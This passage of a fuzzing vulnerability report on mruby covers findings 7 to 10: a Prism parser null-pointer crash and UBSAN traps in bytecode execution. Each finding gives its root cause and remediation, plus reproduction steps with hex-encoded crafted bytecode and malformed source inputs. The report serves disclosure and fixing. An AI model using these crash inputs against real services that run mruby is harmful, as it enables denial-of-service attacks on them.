#   python3 -c "import binascii,sys; open('poc.bin','wb').write(binascii.unhexlify('5249544530343030000000000176000000000030495245500000003130343030000000210003000300000000000000050200003d00000100000268690000010003666f6f004c5641520000001400000001303430300000000176000000ffff454e440000000008'.replace(' ','')))"
#   ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./repro poc.bin
#   # expected exit codes are given per entry (134=SIGABRT ASAN / 132=SIGILL UBSAN trap).
#
# hint: the RITE bytecode path can also be reproduced with a sanitizer-built mruby main program:
#   build/host/bin/mruby -b poc.bin        # RITE bytecode (VUL-1/2/3/4/5/6/8/9/10)
#   build/host/bin/mruby poc.rb            # Ruby source (VUL-7)

```

---

## Finding 7: Prism parser passes null pointer to a nonnull parameter (pm_call_write_read_name_init @ prism.c:2859)

- **Severity**: medium
- **CWE**: CWE-476
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `mrbgems/mruby-compiler/lib/prism/src/prism.c:2859 (pm_call_write_read_name_init, caller pm_call_operator_write_node_create)`

**Root cause.** Malformed Ruby source enters the Prism parser via the source path of mrb_load_detect_file_cxt. While parsing an operator-write expression, pm_call_operator_write_node_create (prism.c:2965) calls pm_call_write_read_name_init (prism.c:2852-2859) passing a null read_name to a parameter declared nonnull, triggering UBSAN 'Passing null pointer as an argument which is declared to never be null', which SIGILLs under -fno-sanitize-recover=all. 62 crash inputs share this root cause.

**Impact.** Parsing specific malformed Ruby source terminates the process with SIGILL (DoS). Without sanitizers the null dereference could segfault directly; if later code dereferences the null pointer there is crash/memory-corruption potential.

**Remediation.** Null-check read_name/write_name at the entry of pm_call_write_read_name_init, or ensure the caller pm_call_operator_write_node_create passes non-null names (empty string instead of NULL) before constructing the call node.

**Reproduction.**

- PoC file: `id:000106,sig:04,src:003513,time:125060,execs:241680,op:havoc,rep:5`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...
(gdb disassembly confirms the UBSAN null-pointer trap)
Program received signal SIGILL, Illegal instruction.
0x00005555558eeb53 in __clang_trap_msg$Undefined Behavior Sanitizer$Passing null pointer as an argument which is declared to never be null () at mrbgems/mruby-compiler/lib/prism/src/prism.c:2859
#0  ... in __clang_trap_msg$Undefined Behavior Sanitizer$Passing null pointer ... () at prism.c:2859
#1  pm_call_write_read_name_init (parser=..., read_name=0x7caff70e0130, write_name=<optimized out>) at prism.c:2852
#2  pm_call_operator_write_node_create (parser=..., target=..., operator=..., value=...) at prism.c:2965
replay exit=132 (SIGILL, UBSAN trap: 'Passing null pointer as an argument which is declared to never be null')
```

**Reproducer command.**

```bash
printf ');\x1d2;\xdfen&&?\n!&=\\\x00\x04\x00\x00\\\\|\\\\\\\\\x08\\\\:\\\\\x00+\\  e\x0c\x0c\x0b\xf5\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c*\x0c\x0c\x01\x0c\x0cnd\nSe\xff 00\x00\x00' > poc.rb
# then build repro per the 'standalone reproduction steps' below and run (the source path is auto-detected, no -b needed):
ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./repro poc.rb
# expected: SIGILL (UBSAN null-pointer trap @ prism.c:2859), exit=132
```

---

## Finding 8: UBSAN undefined behaviour in RITE bytecode execution (mrb_vm_exec @ vm.c:2350)

- **Severity**: medium
- **CWE**: CWE-758
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/vm.c:2350 (mrb_vm_exec)`

**Root cause.** Same input family as VUL-1/4 (RITE bytecode execution chain); the VM hits a UBSAN trap (SIGILL) at vm.c:2350. The location is adjacent to the ASAN over-read point vm.c:2356, so the same malicious instruction stream would very likely become a memory over-read without sanitizers.

**Impact.** SIGILL termination (DoS) when executing malformed bytecode. Together with the adjacent ASAN over-read point, this shows the same instruction stream can escalate to an over-read in release builds.

**Remediation.** Same as VUL-1: bounds-check VM instruction operands to remove the UB source (index/arithmetic).

**Reproduction.**

- PoC file: `id:000110,sig:04,src:000010,time:146785,execs:289140,op:havoc,rep:9`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...
(gdb disassembly confirms the SIGILL trap)
Program received signal SIGILL, Illegal instruction.
0x000055555599d05b in mrb_vm_exec (mrb=<optimized out>, begin_proc=<optimized out>, iseq=<optimized out>) at src/vm.c:2350
#0  mrb_vm_exec (mrb=..., begin_proc=..., iseq=...) at src/vm.c:2350
#1  mrb_load_detect_file_cxt (mrb=..., fp=..., c=...) at mrbgems/mruby-compiler/src/mruby_compat.c:518
#2  LLVMFuzzerTestOneInput (data=..., size=...) at oss-fuzz/mruby_load_detect_file_fuzzer.c:75
replay exit=132 (SIGILL, UBSAN trap instruction ud1)
```

**Reproducer command.**

```bash
# ================= standalone reproduction steps (any machine, no need for this server) =================
#
# prerequisite: clang/llvm + rake + ruby (needed to build mruby). Ubuntu/Debian:
#   apt-get install -y clang ruby rake
#
# 1) obtain the mruby 4.0.0 source and place this report harness into the oss-fuzz/ directory:
#   git clone https://github.com/mruby/mruby.git && cd mruby
#   # save this report's harness_context.harness_code as oss-fuzz/mruby_load_detect_file_fuzzer.c
#
# 2) build libmruby.a (with mruby-compiler/Prism and ASAN+UBSAN, equivalent to the vul image artifact):
#   rake MRUBY_CONFIG=build_config/oss-fuzz.rb build
#   # if that config is absent, you can run:
#   #   make MRUBY_CONFIG=... ; or compile src/*.c directly with clang -- the key is that you need
#   #   -fsanitize=address,undefined -fno-sanitize-recover=all with Prism enabled
#
# 3) compile the single-file reproducer (self-written main, replacing the libFuzzer/AFL driver):
#   cat > main.c <<'EOF'
#   #define _GNU_SOURCE
#   #include <stdio.h>
#   #include <mruby.h>
#   #include <mruby/compile.h>
#   int main(int argc, char **argv) {
#     FILE *fp = fopen(argv[1], "rb");
#     mrb_state *mrb = mrb_open();
#     mrb_ccontext *c = mrb_ccontext_new(mrb);
#     c->capture_errors = TRUE;
#     mrb_load_detect_file_cxt(mrb, fp, c);
#     mrb_ccontext_free(mrb, c);
#     fclose(fp); mrb_close(mrb);
#     return 0;
#   }
#   EOF
#   clang -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all \
#     -I. -Iinclude -Ibuild/host/include -Imrbgems/mruby-compiler/include \
#     -Imrbgems/mruby-compiler/lib/prism/include \
#     main.c build/host/lib/libmruby.a -lm -o repro
#
# 4) write this entry's trigger_paths poc_hex (spaces removed) back to poc.bin and run:
#   python3 -c "import binascii,sys; open('poc.bin','wb').write(binascii.unhexlify('52495445303430300000007d4d41545a303030304952455000000069303430300000005900060006000000000000000000000000000000000000000000000000000000000000000000000000000076000500000568656c6c6f00010000002a031422334455667788051f85eb51b81e09400715313233343536373839303132330000007f3841303132330000'.replace(' ','')))"
#   ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./repro poc.bin
#   # expected exit codes are given per entry (134=SIGABRT ASAN / 132=SIGILL UBSAN trap).
#
# hint: the RITE bytecode path can also be reproduced with a sanitizer-built mruby main program:
#   build/host/bin/mruby -b poc.bin        # RITE bytecode (VUL-1/2/3/4/5/6/8/9/10)
#   build/host/bin/mruby poc.rb            # Ruby source (VUL-7)

```

---

## Finding 9: UBSAN undefined behaviour in RITE bytecode execution (mrb_vm_exec @ vm.c:2685)

- **Severity**: medium
- **CWE**: CWE-758
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/vm.c:2685 (mrb_vm_exec)`

**Root cause.** In the RITE bytecode execution chain the VM hits a UBSAN trap (SIGILL) at vm.c:2685. The location is mid-dispatch; the root cause is still undefined behaviour induced by malicious instruction operands/execution state, same family as VUL-1/8.

**Impact.** SIGILL termination (DoS) when executing malformed bytecode.

**Remediation.** Same as VUL-1: operand bounds checks plus execution-state consistency checks.

**Reproduction.**

- PoC file: `id:000115,sig:04,src:000012,time:152458,execs:299724,op:havoc,rep:2`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...
(gdb disassembly confirms the SIGILL trap)
Program received signal SIGILL, Illegal instruction.
0x000055555599f7e9 in mrb_vm_exec (mrb=<optimized out>, begin_proc=<optimized out>, iseq=<optimized out>) at src/vm.c:2685
#0  mrb_vm_exec (mrb=..., begin_proc=..., iseq=...) at src/vm.c:2685
#1  mrb_load_detect_file_cxt (mrb=..., fp=..., c=...) at mrbgems/mruby-compiler/src/mruby_compat.c:518
#2  LLVMFuzzerTestOneInput (data=..., size=...) at oss-fuzz/mruby_load_detect_file_fuzzer.c:75
replay exit=132 (SIGILL, UBSAN trap instruction ud1)
```

**Reproducer command.**

```bash
# ================= standalone reproduction steps (any machine, no need for this server) =================
#
# prerequisite: clang/llvm + rake + ruby (needed to build mruby). Ubuntu/Debian:
#   apt-get install -y clang ruby rake
#
# 1) obtain the mruby 4.0.0 source and place this report harness into the oss-fuzz/ directory:
#   git clone https://github.com/mruby/mruby.git && cd mruby
#   # save this report's harness_context.harness_code as oss-fuzz/mruby_load_detect_file_fuzzer.c
#
# 2) build libmruby.a (with mruby-compiler/Prism and ASAN+UBSAN, equivalent to the vul image artifact):
#   rake MRUBY_CONFIG=build_config/oss-fuzz.rb build
#   # if that config is absent, you can run:
#   #   make MRUBY_CONFIG=... ; or compile src/*.c directly with clang -- the key is that you need
#   #   -fsanitize=address,undefined -fno-sanitize-recover=all with Prism enabled
#
# 3) compile the single-file reproducer (self-written main, replacing the libFuzzer/AFL driver):
#   cat > main.c <<'EOF'
#   #define _GNU_SOURCE
#   #include <stdio.h>
#   #include <mruby.h>
#   #include <mruby/compile.h>
#   int main(int argc, char **argv) {
#     FILE *fp = fopen(argv[1], "rb");
#     mrb_state *mrb = mrb_open();
#     mrb_ccontext *c = mrb_ccontext_new(mrb);
#     c->capture_errors = TRUE;
#     mrb_load_detect_file_cxt(mrb, fp, c);
#     mrb_ccontext_free(mrb, c);
#     fclose(fp); mrb_close(mrb);
#     return 0;
#   }
#   EOF
#   clang -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all \
#     -I. -Iinclude -Ibuild/host/include -Imrbgems/mruby-compiler/include \
#     -Imrbgems/mruby-compiler/lib/prism/include \
#     main.c build/host/lib/libmruby.a -lm -o repro
#
# 4) write this entry's trigger_paths poc_hex (spaces removed) back to poc.bin and run:
#   python3 -c "import binascii,sys; open('poc.bin','wb').write(binascii.unhexlify('5249544530343030000000404d41545a30303030495245500000002c303430300000001c0002000200000000000000041000017600000000001c00020002000000000000130410020003666f6f00ffff'.replace(' ','')))"
#   ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./repro poc.bin
#   # expected exit codes are given per entry (134=SIGABRT ASAN / 132=SIGILL UBSAN trap).
#
# hint: the RITE bytecode path can also be reproduced with a sanitizer-built mruby main program:
#   build/host/bin/mruby -b poc.bin        # RITE bytecode (VUL-1/2/3/4/5/6/8/9/10)
#   build/host/bin/mruby poc.rb            # Ruby source (VUL-7)

```

---

## Finding 10: UBSAN undefined behaviour in RITE bytecode execution (mrb_vm_exec, unsymbolized location)

- **Severity**: medium
- **CWE**: CWE-758
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/mrb_vm_exec`

**Root cause.** In the RITE bytecode execution chain the VM hits a UBSAN trap (SIGILL) inside mrb_vm_exec; gdb frame0 has no symbolized line (inlined/optimized). Same family as VUL-8/9: malicious instruction operands drive the VM into undefined behaviour. 3 crash inputs share this root cause.

**Impact.** SIGILL termination (DoS) when executing malformed bytecode.

**Remediation.** Same as VUL-1: bounds-check VM instruction operands to remove the UB source.

**Reproduction.**

- PoC file: `id:000116,sig:04,src:000012,time:152481,execs:299755,op:havoc,rep:2`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...
(gdb disassembly confirms the SIGILL trap)
Program received signal SIGILL, Illegal instruction.
0x0000555555a19f1c in mrb_vm_exec (mrb=<optimized out>, begin_proc=<optimized out>, iseq=<optimized out>)
#0  mrb_vm_exec (mrb=..., begin_proc=..., iseq=...)
#1  mrb_load_detect_file_cxt (mrb=..., fp=..., c=...) at mrbgems/mruby-compiler/src/mruby_compat.c:518
#2  LLVMFuzzerTestOneInput (data=..., size=...) at oss-fuzz/mruby_load_detect_file_fuzzer.c:75
replay exit=132 (SIGILL, UBSAN trap instruction)
```

**Reproducer command.**

```bash
# ================= standalone reproduction steps (any machine, no need for this server) =================
#
# prerequisite: clang/llvm + rake + ruby (needed to build mruby). Ubuntu/Debian:
#   apt-get install -y clang ruby rake
#
# 1) obtain the mruby 4.0.0 source and place this report harness into the oss-fuzz/ directory:
#   git clone https://github.com/mruby/mruby.git && cd mruby
#   # save this report's harness_context.harness_code as oss-fuzz/mruby_load_detect_file_fuzzer.c
#
# 2) build libmruby.a (with mruby-compiler/Prism and ASAN+UBSAN, equivalent to the vul image artifact):
#   rake MRUBY_CONFIG=build_config/oss-fuzz.rb build
#   # if that config is absent, you can run:
#   #   make MRUBY_CONFIG=... ; or compile src/*.c directly with clang -- the key is that you need
#   #   -fsanitize=address,undefined -fno-sanitize-recover=all with Prism enabled
#
# 3) compile the single-file reproducer (self-written main, replacing the libFuzzer/AFL driver):
#   cat > main.c <<'EOF'
#   #define _GNU_SOURCE
#   #include <stdio.h>
#   #include <mruby.h>
#   #include <mruby/compile.h>
#   int main(int argc, char **argv) {
#     FILE *fp = fopen(argv[1], "rb");
#     mrb_state *mrb = mrb_open();
#     mrb_ccontext *c = mrb_ccontext_new(mrb);
#     c->capture_errors = TRUE;
#     mrb_load_detect_file_cxt(mrb, fp, c);
#     mrb_ccontext_free(mrb, c);
#     fclose(fp); mrb_close(mrb);
#     return 0;
#   }
#   EOF
#   clang -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all \
#     -I. -Iinclude -Ibuild/host/include -Imrbgems/mruby-compiler/include \
#     -Imrbgems/mruby-compiler/lib/prism/include \
#     main.c build/host/lib/libmruby.a -lm -o repro
#
# 4) write this entry's trigger_paths poc_hex (spaces removed) back to poc.bin and run:
#   python3 -c "import binascii,sys; open('poc.bin','wb').write(binascii.unhexlify('5249544530343030000000404d41545a30303030495245500000002c303430240000001c000200020000000000000004f7000176000000020003666f6f00ffff'.replace(' ','')))"
#   ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./repro poc.bin
#   # expected exit codes are given per entry (134=SIGABRT ASAN / 132=SIGILL UBSAN trap).
#
# hint: the RITE bytecode path can also be reproduced with a sanitizer-built mruby main program:
#   build/host/bin/mruby -b poc.bin        # RITE bytecode (VUL-1/2/3/4/5/6/8/9/10)
#   build/host/bin/mruby poc.rb            # Ruby source (VUL-7)

```

---
